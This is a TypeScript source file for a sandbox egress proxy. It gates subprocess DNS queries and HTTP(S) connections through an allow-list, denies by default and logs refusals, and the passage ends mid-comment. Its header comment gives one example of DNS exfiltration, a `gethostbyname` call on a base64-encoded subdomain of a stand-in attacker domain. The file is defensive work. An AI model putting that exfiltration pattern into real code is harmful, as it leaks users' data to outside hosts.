// Copyright (c) 2026 TechLead 187 LLC
// SPDX-License-Identifier: BUSL-1.1

// harness/runs/egress_proxy.ts — P-SANDBOX.2 (ADR-0166): the mediated subprocess-egress proxy.
//
// P-SANDBOX.1 made the DECLARED `canNetwork` cap real for the DOWNGRADE profiles: a
// suspicious/quarantined chain gets `--unshare-net` — total network deny, the DNS-TXT exfil dies at
// the syscall. But the COMMON case (`trusted-local`, `canNetwork:true`) still ran with raw, unmediated
// network, so a benign-looking `pip install` whose package does `socket.gethostbyname("<b64>.attacker.cn")`
// at import time could still phone home (ADR-0157's named threat, Thom E.'s review). Cutting the network
// entirely there would break `pip install` and every legitimate reach-out.
//
// This module is the middle path: for `canNetwork:true` the sandbox's only route out is a LOOPBACK
// DNS resolver + HTTP proxy that the harness runs (CONNECT tunnels and absolute-form plain-HTTP forwards,
// ADR-0445). Every DNS query, CONNECT and plain-HTTP forward is decided
// by the EXACT SAME brain the agent's own browser/web tools already use — `egressDecisionDetailed`
// (ADR-0062/0106/0108) — so subprocess egress obeys the SAME curated whitelist (P-NETWL), managed
// ceiling (P-ENT.1), and posture (P-NETWL.5) the user already curates. `gethostbyname` on a TXT record
// is now a resolver event we SEE, LOG, and can REFUSE.
//
// FAIL-CLOSED (invariant #3): a subprocess libc call cannot be interactively approved mid-syscall, so
// ONLY an explicit `allow` verdict passes. Everything else — a `prompt` verdict (a foreign ccTLD or a
// public-IP literal under P-NETWL.5's still-prompt heuristics), an unparseable host, or a THROWN
// decision — is DENIED and logged. There is no code path where "cannot decide" becomes "resolve".
//
// REUSE, never re-derive (invariant): the decision function is `egressDecisionDetailed`, imported. The
// still-prompt heuristics (`isForeignTld`/`isPrivateOrLanHost`/IP-literal) already live inside it, so
// mapping `prompt → deny` here EXTENDS them to subprocess DNS for free.
//
// Scope note (honest, recorded in ADR-0166): the proxy + its decision engine + the sandbox_exec
// plumbing (resolv.conf bind + HTTP(S)_PROXY env) land here and are verified at the loopback level on
// every OS. Binding a privileged in-namespace :53 and funnelling RAW-IP sockets that ignore HTTP_PROXY
// (slirp4netns-style) is P-SANDBOX.4 — until then a raw-IP socket is DROPPED by `--unshare-net`, not
// forwarded. New EventName emission (`dns_query_blocked` etc.) is quarantined to P-SANDBOX.3 (inv #8);
// here we keep an in-memory, observable event log and reuse existing block plumbing.

import { createSocket, type Socket as UdpSocket } from "node:dgram";
import { connect as tcpConnect, createServer as createTcpServer, isIP, type Server as TcpServer, type Socket as TcpSocket } from "node:net";
import { getServers } from "node:dns";
import { mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { egressDecisionDetailed, extractHost, LOOKUP_TIMEOUT_MS, lookupAll, withinMs, type EgressContext } from "../../desktop/egress_policy.ts";
import { MAX_AUTHORITY } from "../../desktop/network_whitelist.ts";

export type EgressAction = "allow" | "deny";

/** The reason a subprocess reach-out was allowed or denied — the greppable audit string. */
export interface EgressProxyDecision {
  action: EgressAction;
  /** The (normalized) host we decided on. */
  host: string;
  /** Machine-stable reason: "allowed" | "prompt-not-auto-allowed" | "unparseable-host" | "decision-error" | "unsupported-request". */
  reason: string;
  /** How the underlying brain decided: "whitelist" | "allow-all" | "host" | "fail-closed". */
  via: string;
}

/** One mediated reach-out, kept in an in-memory ring so tests/demos (and, in P-SANDBOX.3, the Security
 *  panel) can observe what the proxy saw. `channel` distinguishes a DNS query from the HTTP proxy
 *  listener; `connect` covers both CONNECT tunnels and absolute-form plain-HTTP forwards (ADR-0445). */
export interface ProxyEvent {
  channel: "dns" | "connect";
  decision: EgressProxyDecision;
}

/** The pluggable decision brain. Returns the RAW verdict (allow/prompt) + how it was reached. Injectable
 *  so tests are hermetic; the default reuses `egressDecisionDetailed` — the agent's own egress brain. */
export type DecideFn = (host: string, ctx?: EgressContext, addresses?: string[]) => { verdict: "allow" | "prompt"; via: string; question?: string; refused?: string };

/** Default brain: ask the exact same `egressDecisionDetailed` the browser/web tools use. IPv6 literals are
 *  bracketed so the URL parses; everything else rides through unchanged (inv: reuse, never re-derive). */
export const defaultDecide: DecideFn = (host, ctx, addresses) => {
  const url = host.includes(":") && !host.startsWith("[") ? `https://[${host}]/` : `https://${host}/`;
  const d = egressDecisionDetailed(url, ctx, addresses);
  return { verdict: d.verdict, via: d.via, ...(d.question && { question: d.question }), ...(d.refused && { refused: d.refused }) };
};

/** P-POLICY.7: an IP address, as the proxy dials it without a lookup. */
const isAddress = (h: string): boolean => isIP(h) !== 0;

/** The longest DNS name, without its trailing dot. */
const MAX_NAME = 253;

/** Normalize a DNS QNAME or a CONNECT `host[:port]` target to a bare host: lowercased, port stripped,
 *  IPv6 unbracketed, trailing dot dropped. The URL parser reads it (egress_policy.ts extractHost), and a name
 *  that is not its own parsed host, case and one trailing dot aside, is refused: the name decided on is the name
 *  resolved and dialed. Returns "" for anything else, which the caller MUST treat as a deny (fail-closed). Pure. */
export function normalizeHost(raw: string): string {
  const h = String(raw ?? "").toLowerCase();
  const name = h.replace(/:\d+$/, "").replace(/\.$/, "");
  if (name.length > MAX_NAME) return "";
  const bareV6 = /^[0-9a-f:.]*$/.test(h) && h.indexOf(":") !== h.lastIndexOf(":");
  const host = h && extractHost(bareV6 ? h : `https://${h}`); // a port out of range has no host
  if (!host) return "";
  if (host.includes(":")) return bareV6 || /^\[[0-9a-f:.]+\](?::\d+)?$/.test(h) ? host : "";
  return name === host ? host : "";
}

/**
 * The security keystone, PURE: decide a single subprocess reach-out to `host`. Only an explicit `allow`
 * verdict passes; a `prompt` (foreign ccTLD / public-IP literal / not-yet-approved host), an unparseable
 * host, or a decision that THROWS all deny. Over-tested (this is the gate the DNS-TXT exfil hits).
 */
export function decideEgress(host: string, decide: DecideFn = defaultDecide, ctx?: EgressContext, addresses?: string[]): EgressProxyDecision {
  const h = normalizeHost(host);
  if (!h) return { action: "deny", host: String(host ?? "").trim(), reason: "unparseable-host", via: "fail-closed" };
  let d: ReturnType<DecideFn>;
  try {
    d = addresses ? decide(h, ctx, addresses) : decide(h, ctx);
  } catch {
    return { action: "deny", host: h, reason: "decision-error", via: "fail-closed" };
  }
  if (d.verdict === "allow") return { action: "allow", host: h, reason: "allowed", via: d.via };
  if (d.refused) return { action: "deny", host: h, reason: `refused: ${d.refused}`, via: d.via };
  return { action: "deny", host: h, reason: d.question ? `prompt-not-auto-allowed: ${d.question}` : "prompt-not-auto-allowed", via: d.via };
}

// ── DNS wire format (RFC 1035): enough to read one question, rebuild it and craft a REFUSED reply ──────

/** The labels of the first question's QNAME (offset 12) and the offset after it; null when malformed or cut short. */
function readQname(buf: Uint8Array): { labels: string[]; end: number } | null {
  const labels: string[] = [];
  let i = 12; // skip the 12-byte header
  let guard = 0;
  while (i < buf.length && guard++ < 128) {
    const len = buf[i]!;
    if (len === 0) return { labels, end: i + 1 };
    if (len & 0xc0) return null; // a compression pointer in a QNAME is malformed for a query: refuse
    i += 1;
    if (i + len > buf.length) return null;
    let label = "";
    for (let j = 0; j < len; j++) label += String.fromCharCode(buf[i + j]!);
    labels.push(label);
    i += len;
  }
  return null;
}

/** The first question's domain, for the record of a refused packet. Malformed / truncated → "". Pure. */
export function parseDnsQuestion(buf: Uint8Array): string {
  return readQname(buf)?.labels.join(".") ?? "";
}

/** What the proxy takes from a DNS query. `ednsSize` is the UDP size of an EDNS record, null without one. */
export interface DnsQuery { name: string; type: number; cls: number; ednsSize: number | null }

/** Read a plain query with exactly one question; null (⇒ deny) for anything else. A label holds printable ASCII
 *  only, and no dot: joined with dots, the labels are the name and nothing else. Pure. */
export function parseDnsQuery(buf: Uint8Array): DnsQuery | null {
  const q = readQname(buf);
  if (!q || q.end + 4 > buf.length) return null;
  const u16 = (at: number) => (buf[at]! << 8) | buf[at + 1]!;
  if (buf[2]! & 0xf8 || u16(4) !== 1) return null; // a reply, another opcode, or not one question
  if (q.labels.some((l) => /[^\x21-\x7e]|\./.test(l))) return null;
  const extra = q.end + 4; // the first additional record; EDNS is type 41 on the root name, its class the UDP size
  const edns = u16(6) === 0 && u16(8) === 0 && u16(10) > 0 && extra + 11 <= buf.length && buf[extra] === 0 && u16(extra + 1) === 41;
  return { name: q.labels.join("."), type: u16(q.end), cls: u16(q.end + 2), ednsSize: edns ? u16(extra + 3) : null };
}

/** The packet sent upstream for an allowed query: the id and flags of `query`, one question for `name`, and an EDNS
 *  record that carries only the UDP size when the query had one. Pure. */
function buildQuery(query: Uint8Array, q: DnsQuery, name: string): Uint8Array {
  const out = [...query.subarray(0, 4), 0, 1, 0, 0, 0, 0, 0, q.ednsSize === null ? 0 : 1];
  for (const l of name.split(".")) out.push(l.length, ...Buffer.from(l, "latin1"));
  out.push(0, q.type >> 8, q.type & 255, q.cls >> 8, q.cls & 255);
  if (q.ednsSize !== null) out.push(0, 0, 41, q.ednsSize >> 8, q.ednsSize & 255, 0, 0, 0, 0, 0, 0);
  return Uint8Array.from(out);
}

/** An empty NOERROR answer to `query`: its header and question, no records. Pure. */
function buildEmptyAnswer(query: Uint8Array): Uint8Array {
  const out = buildRefusal(query.subarray(0, readQname(query)!.end + 4));
  out[3] = 0x80; // RA=1, RCODE=0
  return out;
}

/** A name in a DNS message at `at`, with compression pointers followed: the labels and the offset after it in place.
 *  Null when malformed. */
function readName(buf: Uint8Array, at: number): { labels: Uint8Array[]; end: number } | null {
  const labels: Uint8Array[] = [];
  let end = -1;
  for (let i = at, hops = 0; hops < 128; hops++) {
    const len = buf[i];
    if (len === undefined) return null;
    if (len === 0) return { labels, end: end < 0 ? i + 1 : end };
    if ((len & 0xc0) === 0xc0) {
      if (i + 1 >= buf.length) return null;
      if (end < 0) end = i + 2;
      i = ((len & 0x3f) << 8) | buf[i + 1]!;
      continue;
    }
    if (len & 0xc0 || i + 1 + len > buf.length) return null;
    labels.push(buf.subarray(i + 1, i + 1 + len));
    i += 1 + len;
  }
  return null;
}

const nameBytes = (labels: Uint8Array[]): number[] => [...labels.flatMap((l) => [l.length, ...l]), 0];

/** Types whose data holds names that may be compressed (RFC 1035): NS, CNAME, PTR; MX after a preference; SOA. */
const NAME_DATA: Record<number, { before: number; names: number }> = { 2: { before: 0, names: 1 }, 5: { before: 0, names: 1 }, 12: { before: 0, names: 1 }, 15: { before: 2, names: 1 }, 6: { before: 0, names: 2 } };

/** P-POLICY.7: an upstream answer with the A and AAAA records `ok` refuses left out, and no SVCB or HTTPS record (they
 *  carry address hints). An owner that is the question's name is written as a pointer to it, other names whole; the
 *  authority and additional sections are dropped. An answer with nothing left out keeps the resolver's own bytes. When a
 *  rewritten answer is larger than `limit` bytes (512, or the larger size the client offered), records are left off the
 *  end and the truncated flag is set. Null when the answer cannot be read.
 *  Each address is judged once. Pure. */
export function filterAnswer(answer: Uint8Array, ok: (address: string) => boolean, limit = 512): Uint8Array | null {
  if (answer.length < 12) return null;
  const u16 = (at: number) => (answer[at]! << 8) | answer[at + 1]!;
  if (u16(4) !== 1) return null;
  const q = readName(answer, 12);
  if (!q || q.end + 4 > answer.length) return null;
  const qname = nameBytes(q.labels).join(",").toLowerCase();
  const out: number[] = [...answer.subarray(0, 12), ...answer.subarray(12, q.end + 4)];
  const judged = new Map<string, boolean>();
  const records: number[][] = [];
  let left = false;
  let at = q.end + 4;
  for (let n = u16(6); n > 0; n--) {
    const owner = readName(answer, at);
    if (!owner || owner.end + 10 > answer.length) return null;
    const type = u16(owner.end);
    const len = u16(owner.end + 8);
    const data = owner.end + 10;
    if (data + len > answer.length) return null;
    at = data + len;
    if (type === 64 || type === 65) { left = true; continue; }
    let rdata: number[] = [...answer.subarray(data, data + len)];
    if (type === 1 || type === 28) {
      if (len !== (type === 1 ? 4 : 16)) return null;
      const bytes = answer.subarray(data, data + len);
      const text = type === 1 ? bytes.join(".") : Array.from({ length: 8 }, (_, i) => ((bytes[2 * i]! << 8) | bytes[2 * i + 1]!).toString(16)).join(":");
      if (!judged.has(text)) judged.set(text, ok(text));
      if (!judged.get(text)) { left = true; continue; }
    } else if (NAME_DATA[type]) {
      const { before, names } = NAME_DATA[type]!;
      rdata = [...answer.subarray(data, data + before)];
      let p = data + before;
      for (let i = 0; i < names; i++) {
        const name = readName(answer, p);
        if (!name) return null;
        rdata.push(...nameBytes(name.labels));
        p = name.end;
      }
      rdata.push(...answer.subarray(p, at));
    }
    const ownerBytes = nameBytes(owner.labels);
    const record = [...(ownerBytes.join(",").toLowerCase() === qname ? [0xc0, 12] : ownerBytes), ...answer.subarray(owner.end, owner.end + 8), rdata.length >> 8, rdata.length & 255, ...rdata];
    records.push(record);
  }
  // Nothing left out: the resolver's own bytes up to the end of the answers (its pointers only point back).
  if (!left) {
    const same = Uint8Array.from(answer.subarray(0, at));
    same[8] = 0; same[9] = 0; same[10] = 0; same[11] = 0;
    return same;
  }
  let kept = 0;
  for (const record of records) {
    if (out.length + record.length > limit) { out[2] = out[2]! | 0x02; break; } // TC: the answer was cut
    out.push(...record);
    kept++;
  }
  out[6] = kept >> 8; out[7] = kept & 255;
  out[8] = 0; out[9] = 0; out[10] = 0; out[11] = 0;
  return Uint8Array.from(out);
}

/** Build a REFUSED (RCODE 5) response that echoes the query's header + question and carries no answers.
 *  A denied `gethostbyname` therefore fails to resolve — the exfil channel is dead — and the failure is
 *  a clean DNS error the child sees, not a hang. Pure. */
export function buildRefusal(query: Uint8Array): Uint8Array {
  const out = Uint8Array.from(query);
  if (out.length < 12) return out;
  out[2] = (out[2]! & 0x01) | 0x80; // QR=1, preserve RD, clear opcode/AA/TC
  out[3] = 0x05; // RA=0, Z=0, RCODE=5 (REFUSED)
  out[6] = 0; out[7] = 0; // ANCOUNT = 0
  out[8] = 0; out[9] = 0; // NSCOUNT = 0
  out[10] = 0; out[11] = 0; // ARCOUNT = 0
  return out;
}

// ── the proxy: a loopback DNS resolver + HTTP CONNECT listener, both decision-gated ────────────────────

/** What a started proxy exposes to the sandbox wiring. `resolvConfPath` is a generated `resolv.conf`
 *  bound over the child's /etc/resolv.conf so its stub resolver targets us; `httpProxyUrl` is set as
 *  HTTP(S)_PROXY so libcurl/requests/pip tunnel through us. */
export interface EgressProxyEndpoint {
  host: string;
  dnsPort: number;
  httpPort: number;
  resolvConfPath: string;
  httpProxyUrl: string;
}

export interface EgressProxyOpts {
  decide?: DecideFn;
  ctx?: EgressContext;
  /** Upstream DNS resolver for ALLOWED queries (injectable for tests). Defaults to the system resolver. */
  upstream?: { host: string; port: number };
  /** P-POLICY.7: every address a name resolves to (default: the system resolver). Asked once per request. */
  resolve?: (name: string) => Promise<string[]>;
  /** Cap on the in-memory event ring (oldest dropped). */
  maxEvents?: number;
  onEvent?: (e: ProxyEvent) => void;
}

const LOOPBACK = "127.0.0.1";
/** The 403 a child gets: the name and the kind of refusal, never an address (the event keeps the whole reason). */
const refusal = (d: EgressProxyDecision): string =>
  `HTTP/1.1 403 Forbidden\r\nConnection: close\r\n\r\nLUCID egress proxy: ${d.host} denied (${d.reason.split(":")[0]}).\r\n`;
/** The longest wait for one address to answer a dial. */
const DIAL_TIMEOUT_MS = 5_000;
/** Cap on a buffered plain-HTTP request head (bodies are never buffered). Over it ⇒ 431, refused. */
const MAX_HEAD = 64 * 1024;
/** Cap on a CONNECT line. Over it ⇒ 431, refused before the target is read. */
const MAX_CONNECT_LINE = 8 * 1024;

export class EgressProxy {
  readonly events: ProxyEvent[] = [];
  private readonly decide: DecideFn;
  private readonly resolve: (name: string) => Promise<string[]>;
  private readonly ctx?: EgressContext;
  private readonly upstream: { host: string; port: number };
  private readonly maxEvents: number;
  private readonly onEvent?: (e: ProxyEvent) => void;
  private dns?: UdpSocket;
  private http?: TcpServer;
  private live = false;
  private ep: EgressProxyEndpoint | null = null;
  private readonly sockets = new Set<TcpSocket>();

  constructor(opts: EgressProxyOpts = {}) {
    this.decide = opts.decide ?? defaultDecide;
    this.resolve = opts.resolve ?? lookupAll;
    this.ctx = opts.ctx;
    const sys = safeSystemResolver();
    this.upstream = opts.upstream ?? { host: sys, port: 53 };
    this.maxEvents = opts.maxEvents ?? 500;
    this.onEvent = opts.onEvent;
  }

  running(): boolean {
    return this.live;
  }
  endpoint(): EgressProxyEndpoint | null {
    return this.ep;
  }

  /** PURE-ish helper (the decision is pure; the logging is the side effect): decide + record one host. */
  decideHost(host: string, channel: "dns" | "connect"): EgressProxyDecision {
    // A DNS name has no port.
    if (channel === "dns" && host.includes(":")) return this.record(channel, { action: "deny", host, reason: "unparseable-host", via: "fail-closed" });
    return this.record(channel, decideEgress(host, this.decide, this.ctx));
  }

  /** P-POLICY.7: decide a target to dial. A name allowed by itself is looked up once, in time, and decided again
   *  with its addresses; the result names the addresses to dial, in order. A name refused by itself or an address
   *  is not looked up. Only the final decision is logged. */
  private async decideTarget(host: string): Promise<{ decision: EgressProxyDecision; addresses: string[] }> {
    const first = decideEgress(host, this.decide, this.ctx);
    if (first.action === "deny" || isAddress(first.host)) return { decision: this.record("connect", first), addresses: [first.host] };
    let addresses: string[] = [];
    try {
      const got: unknown = await withinMs(this.resolve(first.host), LOOKUP_TIMEOUT_MS);
      if (Array.isArray(got) && got.every((a) => typeof a === "string" && isAddress(a))) addresses = got;
    } catch {
      /* no answer in time: refused below */
    }
    if (!addresses.length) {
      return { decision: this.record("connect", { action: "deny", host: first.host, reason: "lookup-failed", via: "fail-closed" }), addresses: [] };
    }
    return { decision: this.record("connect", decideEgress(first.host, this.decide, this.ctx, addresses)), addresses };
  }

  /** Every decision is logged here. A refused name can be any text: at most MAX_NAME characters of it are kept. */
  private record(channel: "dns" | "connect", full: EgressProxyDecision): EgressProxyDecision {
    const decision = full.host.length > MAX_NAME ? { ...full, host: full.host.slice(0, MAX_NAME) } : full;
    const event: ProxyEvent = { channel, decision };
    this.events.push(event);
    if (this.events.length > this.maxEvents) this.events.shift();
    try {
      this.onEvent?.(event);
    } catch {
      /* an observer must never break mediation */
    }
    return decision;
  }

  /** Bring up both listeners on loopback and write the generated resolv.conf. Idempotent: a second call
   *  returns the existing endpoint. `dnsPort`/`httpPort` default to ephemeral (tests); the live spawn
   *  wiring requests fixed ports. */
  async start(o: { host?: string; dnsPort?: number; httpPort?: number } = {}): Promise<EgressProxyEndpoint> {
    if (this.live && this.ep) return this.ep;
    const host = o.host ?? LOOPBACK;
    const dnsPort = await this.startDns(host, o.dnsPort ?? 0);
    const httpPort = await this.startHttp(host, o.httpPort ?? 0);
    const dir = mkdtempSync(join(tmpdir(), "lucid-egress-"));
    const resolvConfPath = join(dir, "resolv.conf");
    // A stub resolver reads only `nameserver`; the port is implied :53 in-namespace (P-SANDBOX.4 binds it).
    writeFileSync(resolvConfPath, `# LUCID mediated egress (P-SANDBOX.2, ADR-0166)\nnameserver ${host}\noptions timeout:2 attempts:1\n`, "utf8");
    this.live = true;
    this.ep = { host, dnsPort, httpPort, resolvConfPath, httpProxyUrl: `http://${host}:${httpPort}` };
    return this.ep;
  }

  /** Tear both listeners down and drop any in-flight tunnels. After stop(), the endpoint is gone and a
   *  child steered here can no longer resolve/connect — the fail-closed "proxy dead ⇒ egress denied". */
  async stop(): Promise<void> {
    this.live = false;
    this.ep = null;
    for (const s of this.sockets) {
      try {
        s.destroy();
      } catch {
        /* best effort */
      }
    }
    this.sockets.clear();
    await new Promise<void>((res) => (this.dns ? this.dns.close(() => res()) : res()));
    await new Promise<void>((res) => (this.http ? this.http.close(() => res()) : res()));
    this.dns = undefined;
    this.http = undefined;
  }

  /** Bind the DNS listener. Tries the requested port (the live wiring asks for a privileged :53 so a
   *  bound resolv.conf can point at us) and, if that bind fails (EACCES on an unprivileged host, or the
   *  port is taken), FALLS BACK to an ephemeral port instead of failing the whole proxy. The caller reads
   *  the returned port: a non-:53 result means it must NOT bind resolv.conf (DNS stays with the host
   *  resolver; HTTP(S) is still mediated). This keeps the proxy always-up and never bricks networking. */
  private async startDns(host: string, port: number): Promise<number> {
    try {
      return await this.bindDns(host, port);
    } catch {
      if (port === 0) throw new Error("could not bind the mediated DNS listener on an ephemeral port");
      return this.bindDns(host, 0); // graceful degrade: ephemeral (⇒ caller skips the resolv.conf bind)
    }
  }

  private bindDns(host: string, port: number): Promise<number> {
    return new Promise((resolve, reject) => {
      const sock = createSocket("udp4");
      const onErr = (e: unknown) => {
        sock.removeAllListeners();
        try {
          sock.close();
        } catch {
          /* ignore */
        }
        reject(e);
      };
      sock.once("error", onErr);
      sock.bind(port, host, () => {
        sock.removeListener("error", onErr);
        sock.on("error", () => {
          /* a per-datagram error must not tear the listener down */
        });
        sock.on("message", (msg, rinfo) => this.onDnsQuery(sock, msg, rinfo.port, rinfo.address));
        this.dns = sock;
        resolve(sock.address().port);
      });
    });
  }

  private onDnsQuery(sock: UdpSocket, msg: Buffer, port: number, address: string): void {
    const query = parseDnsQuery(msg);
    const decision = query
      ? this.decideHost(query.name, "dns")
      : this.record("dns", { action: "deny", host: parseDnsQuestion(msg), reason: "unparseable-host", via: "fail-closed" });
    // P-POLICY.7: SVCB and HTTPS records carry address hints, and a question for every type (255) could bring them:
    // every name gets an empty answer, never asked upstream, and clients use A and AAAA.
    if (query && (query.type === 64 || query.type === 65 || query.type === 255)) {
      try {
        sock.send(buildEmptyAnswer(msg), port, address);
      } catch {
        /* ignore */
      }
      return;
    }
    if (!query || decision.action === "deny") {
      try {
        sock.send(buildRefusal(msg), port, address); // REFUSED — never touches the upstream
      } catch {
        /* the child sees no reply ⇒ still fails closed */
      }
      return;
    }
    // Allowed: send a query rebuilt from the decided name to the upstream resolver and relay its answer, filtered.
    const relay = createSocket("udp4");
    let done = false;
    const finish = () => {
      if (done) return;
      done = true;
      try {
        relay.close();
      } catch {
        /* ignore */
      }
    };
    const timer = setTimeout(() => {
      // Upstream did not answer in time — send REFUSED rather than hang (fail-closed on the timeout too).
      try {
        sock.send(buildRefusal(msg), port, address);
      } catch {
        /* ignore */
      }
      finish();
    }, 4000);
    relay.on("error", () => {
      clearTimeout(timer);
      try {
        sock.send(buildRefusal(msg), port, address);
      } catch {
        /* ignore */
      }
      finish();
    });
    relay.on("message", (answer) => {
      clearTimeout(timer);
      try {
        // Addresses the decision refuses for this name are left out of the answer.
        const ok = (a: string) => decideEgress(decision.host, this.decide, this.ctx, [a]).action === "allow";
        sock.send(filterAnswer(answer, ok, Math.max(512, query.ednsSize ?? 0)) ?? buildRefusal(msg), port, address);
      } catch {
        /* ignore */
      }
      finish();
    });
    try {
      relay.send(buildQuery(msg, query, decision.host), this.upstream.port, this.upstream.host);
    } catch {
      clearTimeout(timer);
      try {
        sock.send(buildRefusal(msg), port, address);
      } catch {
        /* ignore */
      }
      finish();
    }
  }

  private startHttp(host: string, port: number): Promise<number> {
    return new Promise((resolve, reject) => {
      const server = createTcpServer((client) => this.onHttpClient(client));
      server.on("error", reject);
      server.listen(port, host, () => {
        this.http = server;
        const addr = server.address();
        resolve(typeof addr === "object" && addr ? addr.port : port);
      });
    });
  }

  private onHttpClient(client: TcpSocket): void {
    this.sockets.add(client);
    client.once("close", () => this.sockets.delete(client));
    client.on("error", () => client.destroy());
    client.once("data", (chunk) => {
      const eol = chunk.indexOf("\r\n");
      const line = chunk.toString("latin1", 0, eol < 0 ? chunk.length : eol);
      if (line.length > MAX_CONNECT_LINE && /^CONNECT\s/i.test(line)) {
        this.record("connect", { action: "deny", host: "", reason: "unsupported-request", via: "fail-closed" });
        client.end("HTTP/1.1 431 Request Header Fields Too Large\r\nConnection: close\r\n\r\nLUCID egress proxy: the CONNECT line is too long.\r\n");
        return;
      }
      const m = /^CONNECT\s+(\S+)\s+HTTP\/1\.[01]/i.exec(line);
      if (!m) {
        this.forward(client, chunk); // ADR-0445: absolute-form plain HTTP, same brain; anything else refused
        return;
      }
      const target = m[1]!;
      client.pause();
      void this.decideTarget(target).then(({ decision, addresses }) => {
        if (decision.action === "deny") {
          client.end(refusal(decision));
          return;
        }
        const portMatch = /:(\d+)$/.exec(target);
        this.dial(client, addresses, portMatch ? Number(portMatch[1]) : 443, null);
      });
    });
  }

  /** ADR-0445: forward one absolute-form plain-HTTP request (`GET http://host:port/path HTTP/1.1`), the
   *  shape local model servers (ollama, llama.cpp, vLLM) receive from a client under HTTP_PROXY. The
   *  host goes through the SAME `decideHost` as CONNECT; deny ⇒ 403 and the target is never dialed. The
   *  head is buffered (capped) only to rewrite it to origin-form with `Connection: close`; bodies in both
   *  directions are piped unbuffered, so SSE/chunked streams flow for as long as the server sends. */
  private forward(client: TcpSocket, first: Buffer | string): void {
    let buf = typeof first === "string" ? Buffer.from(first, "latin1") : first; // no setEncoding ⇒ always a Buffer
    const refuse = (status: string) => {
      client.removeListener("data", onData);
      const line = buf.toString("latin1").split("\r\n", 1)[0] ?? "";
      this.record("connect", { action: "deny", host: hostFromAbsoluteUri(line), reason: "unsupported-request", via: "fail-closed" });
      client.end(`HTTP/1.1 ${status}\r\nConnection: close\r\n\r\nLUCID egress proxy: only CONNECT tunnels and absolute-form http:// requests are mediated (ADR-0166, ADR-0445).\r\n`);
    };
    const onData = (more: Buffer) => {
      buf = Buffer.concat([buf, more]);
      tryHead();
    };
    const tryHead = () => {
      const end = buf.indexOf("\r\n\r\n");
      if (end < 0) {
        if (buf.length > MAX_HEAD) refuse("431 Request Header Fields Too Large");
        return;
      }
      client.removeListener("data", onData);
      client.pause(); // body bytes wait in the socket until the upstream is up
      const [line = "", ...headers] = buf.subarray(0, end).toString("latin1").split("\r\n");
      const m = /^([A-Z]+) (http:\/\/\S+) (HTTP\/1\.[01])$/i.exec(line);
      // The parser skips any number of slashes before the authority, and reads a backslash as one.
      const authority = m?.[2]!.replace(/^http:[\\/]+/i, "").split(/[\\/?#]/, 1)[0] ?? "";
      if (authority.length > MAX_AUTHORITY) return refuse("431 Request Header Fields Too Large");
      let url: URL | null = null;
      try {
        url = m ? new URL(m[2]!) : null;
      } catch {
        /* unparseable ⇒ refused below */
      }
      if (!m || !url) return refuse("400 Bad Request");
      void this.decideTarget(url.host).then(({ decision, addresses }) => {
        if (decision.action === "deny") {
          client.end(refusal(decision)); // byte-identical to a denied CONNECT
          return;
        }
        // Origin-form, Host from the URI (RFC 9112 3.2.2), hop-by-hop headers dropped, one request per connection.
        const kept = headers.filter((h) => !/^(host|connection|proxy-connection|keep-alive|proxy-authorization)\s*:/i.test(h));
        const head = [`${m[1]} ${url!.pathname}${url!.search} ${m[3]}`, `Host: ${url!.host}`, ...kept, "Connection: close", "", ""].join("\r\n");
        this.dial(client, addresses, Number(url!.port || 80), Buffer.concat([Buffer.from(head, "latin1"), buf.subarray(end + 4)]));
      });
    };
    client.on("data", onData);
    tryHead();
  }

  /** Dial the checked `addresses` in order (each within the time limit) and pipe the client to the first that
   *  answers. `head` is written first for a plain HTTP request; null answers a CONNECT. None answers: 502. */
  private dial(client: TcpSocket, addresses: string[], port: number, head: Buffer | null): void {
    let connected = false;
    const badGateway = () => {
      if (!connected) client.end("HTTP/1.1 502 Bad Gateway\r\nConnection: close\r\n\r\n");
      else client.destroy();
    };
    const attempt = (i: number): void => {
      const address = addresses[i];
      if (address === undefined || client.destroyed) return badGateway();
      let upstream: TcpSocket;
      let next = false;
      const fail = () => {
        clearTimeout(timer);
        upstream?.destroy();
        if (connected) return badGateway();
        if (!next) { next = true; attempt(i + 1); }
      };
      const timer = setTimeout(fail, DIAL_TIMEOUT_MS);
      try {
        upstream = tcpConnect({ host: address, port }, () => {
          clearTimeout(timer);
          connected = true;
          if (head) upstream.write(head);
          else client.write("HTTP/1.1 200 Connection Established\r\nConnection: close\r\n\r\n");
          client.pipe(upstream);
          upstream.pipe(client);
          client.resume();
        });
      } catch {
        return fail();
      }
      this.sockets.add(upstream);
      upstream.once("close", () => this.sockets.delete(upstream));
      client.once("close", () => upstream.destroy());
      upstream.on("error", fail);
    };
    attempt(0);
  }
}

/** First system DNS server, or a safe public fallback. Never throws — a bad resolver list must not stop
 *  the proxy from coming up (a denied query never reaches the upstream anyway). */
function safeSystemResolver(): string {
  try {
    const s = getServers().filter((x) => x && !x.startsWith("fe80"));
    return s[0] ?? "1.1.1.1";
  } catch {
    return "1.1.1.1";
  }
}

/** P-SANDBOX.3 (ADR-0167): the audit fields for a BLOCKED subprocess reach-out, or null when the event
 *  was allowed (the audit trail records refusals, not every resolve — an allowed reach-out is normal
 *  traffic). Neutral shape (no desktop types) so the harness stays decoupled; the desktop sink maps this
 *  to a canonical SecurityEvent (category `egress`) and emits it through the SAME audit/OCSF pipeline
 *  P-REPORT.10's network reach-outs use. Pure. The `type` values mirror ADR-0157's names. */
export function egressBlockAudit(ev: ProxyEvent): { type: string; tool: string; host: string; reason: string } | null {
  if (ev.decision.action !== "deny") return null;
  const host = ev.decision.host || "(unparsed)";
  return ev.channel === "dns"
    ? { type: "dns_query_blocked", tool: "subprocess-dns", host, reason: `subprocess DNS to ${host} denied (${ev.decision.reason})` }
    : { type: "subprocess_egress_blocked", tool: "subprocess-connect", host, reason: `subprocess CONNECT to ${host} denied (${ev.decision.reason})` };
}

/** Best-effort host from an absolute-URI request line (`GET http://host/path HTTP/1.1`) so the deny is
 *  still logged with the intended host. Returns "" when it can't parse or is too long to (⇒ deny). Pure. */
export function hostFromAbsoluteUri(line: string): string {
  const m = /^\S+\s+([a-z]+:\/\/([^/?#\s]+))/i.exec(line);
  if (!m || m[2]!.length > MAX_AUTHORITY) return "";
  try {
    return new URL(m[1]!).hostname;
  } catch {
    return "";
  }
}

// ── shared singleton for the live spawn wiring ─────────────────────────────────────────────────────────
let shared: EgressProxy | null = null;
/** The last start in flight: starts run one at a time. */
let starting: Promise<unknown> = Promise.resolve();

/** Lazily start (once) a process-wide mediated-egress proxy for the live omp spawn. Returns the running
 *  endpoint, or null if it could not come up — in which case the sandbox wiring FALLS BACK to network-off
